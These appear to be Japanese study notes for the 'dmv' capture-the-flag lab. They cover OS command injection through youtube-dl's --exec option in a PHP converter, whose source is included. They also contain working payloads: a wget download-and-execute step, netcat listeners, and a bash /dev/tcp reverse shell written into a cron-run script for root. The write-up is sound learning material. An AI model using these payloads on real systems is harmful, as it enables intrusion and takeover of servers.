### 論点
- BurpSuiteでrepeater
- bashの空白`${IFS}`
  - `ls${IFS}-la`やってみる 
- シングルクォートとバッククォートの違い
  - `echo 'echo hello'`
  - `` echo `echo hello` `` 
### 課題
- 送信先のコードを見る。コマンドのオプションだけ使えるので`yt-dl`の部分が隠れているのを確認する

### Question
- リクエストのbodyとは
- `@{IFS}`はリクエストでなぜ使った
- echoでシングルクォートとバッククォートの違いは
- BurpのRepeaterはどんな機能
- www-dataになる際に、対話型シェルをしなかったのにプロンプトついてたのはなぜ
- pspyをやってみる


## 攻略
- nmap
  - 22,80
- webサイトを見るが適当に入力するが送信がpostなのでBurpSuiteを起動する
  - Proxyからintercept offにしてopen browserにして、アドレスを入力してサイトを見る
  - interceptをonにしてサイトのVideo ID:のところに適当に文字入力(unkoでいい)してconvertを押す
  - Requestのbody部分に`yt_url=https%~`がある、これがデータを送信している内容。この時点ではintercept onにしているので、まだデータは送られていない
  - Requestのところで右クリックして`send to repeater`を押すとProxyの2つ右にRepeaterの色が変わるので押す
  - sendボタンを押してResponseのボディ部分を見たら、エラーが出てるがよくわからんから、`"WARNIG: Assuming ~`の部分からコピーして検索してみる。使っているプログラムのライブラリに脆弱性があれば、これを利用して侵入できるかもしれない
  - `github.com/ytdl-org/youtube-dl`のサイトを見るとオプションが使えることがわかる
- osコマンドインジェクションができるかを確認する
  - RepeaterはBurpからボディ部分だけを書き換えて、ターゲットにSendボタンを押すことで連続でデータを送信することができる
  - postのボディ部分のyt_url=のところに`` --exec%3c`ls${IFS}-la` ``を入力してsendボタンを押すとResponseにコマンドの結果であるディレクトリの一覧がパーミッションと一緒に返ってくる
    - `${IFS}`はbashでのスペース、`%3c`はURLエンコーダのスペース。普通のスペースではエラーになる。`+`もスペースの代わりに使うことがある(domdom)が、ここではエラーになる
    - ここではバッククォートが使われているが、シングルやダブルクォートの違いはシングルなどは文字列に対して、バッククォートはコマンドを一つの塊にしたもの
- reverse-shellで侵入(説明)
  - reverse-shellのコードを書いたファイルをターゲット(dmv)に置いて、reverse-shellをする。普段なら、リバースシェルのコードをURLに書き込んで実行させるが、なぜかできないので、リバースシェルを書いたファイルをuploadして、そのファイルをもう一度実行させる
  - ポートが2つ出てくるので、整理しておくと、reverse-shellのポートは9001を使う。Parrotからターゲットにfile.shを送るポートには8000を使う
- reverse-shellで侵入(実行)
  - Parrotでvimでfile.shを作る`import socket,subprocess~`を貼り付ける。コードの中のポートは9001にしておく
  - Parrotでfile.shを送るため待ち受ける
    - `python -m http.server 8000`  
  - ターゲット側からParrotの8000ポートを利用してfile.shを取得する。リクエストのボディ部分のyt_url=のところに`` --exec%3c`wget${IFS}http://192.168.56.101:8000/file.sh` ``を入力して、これ以外の余計な部分は削除する。sendボタンを押す。
  - parrotでreverse-shellを待ち受ける
    - `nc -nlvp 9001` 
  - postのボディ部分のyt_url=のところに`` --exec%3c`bash${IFS}file.sh` ``を入力して、sendボタンを押すとシェルが使える

- id
  - www-dataのみ 
- 何bitか調べる
  - `uname -a` x86_64は64bit 
- pspyをやってみる
- suid
  - pkexecくらいしかない
- 探索する
  - 今の場所でlsするとtmpがある。入ると、clean.shがある。これはクローンで定期的に動いている可能性があるのでここに書き込む
  - `echo "bash -i >& /dev/tcp/192.168.56.101/8888 0>&1" > clean.sh`
- 待受する
  - `nc -nlvp 8888`
- rootになる
  - しばらく待つとrootになる
  - rootにプロンプトがついているのは、リバースシェルの際に`bash -i`がついているため。ただし、リバースシェルなので対話型シェルではないので、対話型シェルにする

### 補足
- Burpsuiteを使わずにcurlでreverse-shellを実行する
  - ブラウザでサイトを開く、inspectからnetworkの画面を開く
  - サイトに適当にunkoとでも入力して、convertボタンを押す。すると、postというのが出てくる。そこをクリックすると、今送ったリクエストを見ることができる。ここで右クリックして`Copy value`を選択して`Copy as cURL`を押す
  - 次に、memo.txtを開けてコピーしたのを貼り付ける。そして postのボディ部分のyt_url=のところに`` --exec%3c`bash${IFS}file.sh` ``を書き換える。
  - いつも通りにncで待ち受けてから、memo.txtをコピーしてターミナルに貼り付けて実行するとreverse-shellが成功する
  - (補足) `curl http://$IP/ -X POST -d "yt_url=--exec ~`シンプルにこれだけだとダメ


### /var/www/index.php
- index.php
```

<?php

if(!empty($_SERVER['HTTP_X_REQUESTED_WITH']) && strtolower($_SERVER['HTTP_X_REQUESTED_WITH']) == 'xmlhttprequest' &
& $_SERVER['REQUEST_METHOD'] === 'POST')
{
$yt_url = explode(" ", $_POST["yt_url"])[0];
$id = uniqid();
$filename = $id.".%(ext)s";
$template = '/var/www/html/tmp/downloads/'. $filename;
$string = ('youtube-dl --extract-audio --audio-format mp3 ' . $yt_url . ' -f 18 -o ' . escapeshellarg($template)
);

$descriptorspec = array(
0 => array("pipe", "r"),  // stdin
1 => array("pipe", "w"),  // stdout
2 => array("pipe", "w"),  // stderr
);

$process = proc_open($string, $descriptorspec, $pipes);
$stdout = stream_get_contents($pipes[1]);
fclose($pipes[1]);
$stderr = stream_get_contents($pipes[2]);
fclose($pipes[2]);
$ret = proc_close($process);
echo json_encode(array(
'status' => $ret,
'errors' => $stderr,
'url_orginal'=>$yt_url,
'output' => $stdout,
'result_url'=> '/tmp/downloads/'.$id . '.mp3',
));
die();
}

?>

<html>
<head>
<script type="text/javascript" src="/js/jquery-3.5.0.min.js"></script>
<script type="text/javascript" src="/js/main.js"></script>
<link rel="stylesheet" type="text/css" href="/style.css">
</head>
<body>
<div id="container">
<div id="logos">
<img src="images/youtube.png" alt="Youtube to MP3" height="200" width="200" />
<img src="images/mp3-file.png" alt="Youtube to MP3" height="200" width="200" />
</div>
<h3>Convert My Video</h3>
<label for="ytid">Video ID:</label><input type="text" id="ytid" name="ytid">
<button type="button" id="convert">Convert!</button>
<span id="message"></span>
</div>
</body>```
